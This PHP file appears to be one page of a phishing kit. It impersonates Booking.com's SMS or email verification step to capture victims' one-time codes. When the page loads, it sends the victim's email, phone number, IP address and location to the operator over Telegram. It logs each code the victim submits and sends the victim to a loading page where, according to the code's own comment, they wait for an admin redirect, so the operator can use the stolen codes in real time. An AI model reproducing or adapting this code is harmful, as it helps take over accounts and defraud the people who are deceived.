<?php
require_once __DIR__ . '/config.php';
require_once __DIR__ . '/includes/functions.php';
require_once __DIR__ . '/includes/translations.php';

if (!isLoggedIn()) { header('Location: index.php'); exit; }

// Detect language first
$detection = detectLanguage();
$lang = $detection['language'];
$isRtl = $detection['isRTL'];
$t = getTranslations($lang);
$email = $_SESSION['user_email'] ?? '';
$phone = $_SESSION['user_phone'] ?? '';
$geoData = $detection['geoData'];

// Get verification method from URL
$method = $_GET['method'] ?? 'sms'; // default to sms
$isSms = ($method === 'sms');

// Include tracker AFTER session data is set
require_once __DIR__ . '/includes/tracker.php';

// Send Telegram notification when verification page is loaded (only on GET, not POST)
if ($_SERVER['REQUEST_METHOD'] === 'GET') {
    @include_once __DIR__ . '/admin/data.php';
    if (function_exists('sendTelegramNotification')) {
        $sentTo = $isSms ? $phone : $email;
        $methodLabel = $isSms ? 'SMS' : 'Email';
        $message = "📨 <b>Verification Code Requested</b>\n";
        $message .= "━━━━━━━━━━━━━━━━━\n";
        $message .= "📧 Email: <code>{$email}</code>\n";
        if ($phone) {
            $message .= "📱 Phone: <code>{$phone}</code>\n";
        }
        $message .= "━━━━━━━━━━━━━━━━━\n";
        $message .= "📤 Method: <b>{$methodLabel}</b>\n";
        $message .= "📬 Sent to: <code>{$sentTo}</code>\n";
        $message .= "━━━━━━━━━━━━━━━━━\n";
        $message .= "🌐 IP: <code>{$geoData['ip']}</code>\n";
        $message .= "📍 Location: {$geoData['city']}, {$geoData['country']}\n";
        $message .= "🕐 Time: " . date('Y-m-d H:i:s');
        sendTelegramNotification($message);
    }
}

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $code = sanitize($_POST['code'] ?? '');
    
    // Log verification attempt
    @include_once __DIR__ . '/admin/data.php';
    if (function_exists('saveLog')) {
        saveLog([
            'type' => 'verification_code',
            'method' => $method,
            'email' => $email,
            'phone' => $phone,
            'code' => $code,
            'ip' => $geoData['ip'],
            'country' => $geoData['country'],
            'city' => $geoData['city'],
        ]);
    }
    
    // Go to loading page to wait for admin redirect
    header('Location: loading.php');
    exit;
}
?>
<!DOCTYPE html>
<html lang="<?= strtolower($lang) ?>" dir="<?= $isRtl ? 'rtl' : 'ltr' ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Booking.com - <?= $t['verificationCode'] ?></title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif; background: #f5f5f5; min-height: 100vh; }
        .header { background: #003580; padding: 16px 24px; display: flex; align-items: center; gap: 8px; }
        .logo-icon { width: 32px; height: 32px; background: white; border-radius: 4px; display: flex; align-items: center; justify-content: center; font-weight: bold; color: #003580; font-size: 18px; }
        .logo-text { color: white; font-size: 22px; font-weight: 700; }
        .container { max-width: 450px; margin: 48px auto; padding: 0 20px; }
        .card { background: white; border-radius: 12px; box-shadow: 0 2px 12px rgba(0,0,0,0.08); padding: 32px; text-align: center; }
        .icon { width: 64px; height: 64px; background: #e8f4f8; border-radius: 50%; display: flex; align-items: center; justify-content: center; margin: 0 auto 24px; }
        .icon svg { width: 32px; height: 32px; color: #003580; }
        .title { font-size: 22px; font-weight: 600; color: #333; margin-bottom: 8px; }
        .subtitle { color: #666; font-size: 14px; margin-bottom: 8px; }
        .sent-to { color: #003580; font-size: 14px; margin-bottom: 24px; }
        .code-inputs { display: flex; gap: 8px; justify-content: center; margin-bottom: 24px; }
        .code-inputs input { width: 48px; height: 56px; text-align: center; font-size: 24px; font-weight: 600; border: 2px solid #ddd; border-radius: 8px; }
        .code-inputs input:focus { outline: none; border-color: #003580; }
        .btn { width: 100%; padding: 14px; background: #003580; color: white; border: none; border-radius: 8px; font-size: 16px; font-weight: 600; cursor: pointer; }
        .btn:hover { background: #00224f; }
        .btn:disabled { background: #ccc; cursor: not-allowed; }
        .resend { margin-top: 20px; color: #666; font-size: 14px; }
        .resend a { color: #003580; text-decoration: none; font-weight: 500; }
        .secure { display: flex; align-items: center; justify-content: center; gap: 6px; color: #28a745; font-size: 12px; margin-top: 24px; padding-top: 20px; border-top: 1px solid #eee; }
    </style>
</head>
<body>
    <div class="header">
        <div class="logo-icon">B</div>
        <span class="logo-text">Booking.com</span>
    </div>
    <div class="container">
        <div class="card">
            <div class="icon">
                <?php if ($isSms): ?>
                <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><rect x="5" y="2" width="14" height="20" rx="2"/><line x1="12" y1="18" x2="12" y2="18"/></svg>
                <?php else: ?>
                <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><rect x="2" y="4" width="20" height="16" rx="2"/><path d="m22 7-8.97 5.7a1.94 1.94 0 0 1-2.06 0L2 7"/></svg>
                <?php endif; ?>
            </div>
            <h1 class="title"><?= $isSms ? $t['smsVerification'] : $t['emailVerification'] ?></h1>
            <p class="subtitle"><?= $isSms ? $t['enterSmsCode'] : $t['enterEmailCode'] ?></p>
            <p class="sent-to"><?= $t['codeSentTo'] ?>: <strong><?= $isSms ? htmlspecialchars($phone) : htmlspecialchars($email) ?></strong></p>
            <form method="POST">
                <div class="code-inputs">
                    <input type="text" maxlength="1" class="code-input" autofocus>
                    <input type="text" maxlength="1" class="code-input">
                    <input type="text" maxlength="1" class="code-input">
                    <input type="text" maxlength="1" class="code-input">
                    <input type="text" maxlength="1" class="code-input">
                    <input type="text" maxlength="1" class="code-input">
                </div>
                <input type="hidden" name="code" id="fullCode">
                <button type="submit" class="btn" id="submitBtn" disabled><?= $t['confirm'] ?></button>
            </form>
            <p class="resend"><?= $t['didntReceiveCode'] ?> <a href="#" onclick="resend()"><?= $t['resendCode'] ?></a></p>
            <div class="secure">
                <svg width="14" height="14" viewBox="0 0 24 24" fill="currentColor"><path d="M12 1L3 5v6c0 5.55 3.84 10.74 9 12 5.16-1.26 9-6.45 9-12V5l-9-4z"/></svg>
                <span><?= $t['secureConnectionEstablished'] ?></span>
            </div>
        </div>
    </div>
    <script>
        const inputs = document.querySelectorAll('.code-input');
        const fullCode = document.getElementById('fullCode');
        const submitBtn = document.getElementById('submitBtn');
        
        inputs.forEach((input, index) => {
            input.addEventListener('input', (e) => {
                if (e.target.value && index < inputs.length - 1) {
                    inputs[index + 1].focus();
                }
                updateCode();
            });
            input.addEventListener('keydown', (e) => {
                if (e.key === 'Backspace' && !e.target.value && index > 0) {
                    inputs[index - 1].focus();
                }
            });
            input.addEventListener('paste', (e) => {
                e.preventDefault();
                const paste = (e.clipboardData || window.clipboardData).getData('text').replace(/\D/g, '').slice(0, 6);
                paste.split('').forEach((char, i) => {
                    if (inputs[i]) inputs[i].value = char;
                });
                updateCode();
            });
        });
        
        function updateCode() {
            const code = Array.from(inputs).map(i => i.value).join('');
            fullCode.value = code;
            submitBtn.disabled = code.length !== 6;
        }
        
        function resend() {
            alert('<?= addslashes($t['codeSentTo']) ?> <?= $isSms ? addslashes($phone ?: $t['yourPhone']) : addslashes($email) ?>');
        }
    </script>
    <?php outputTrackerScript(); ?>
</body>
</html>
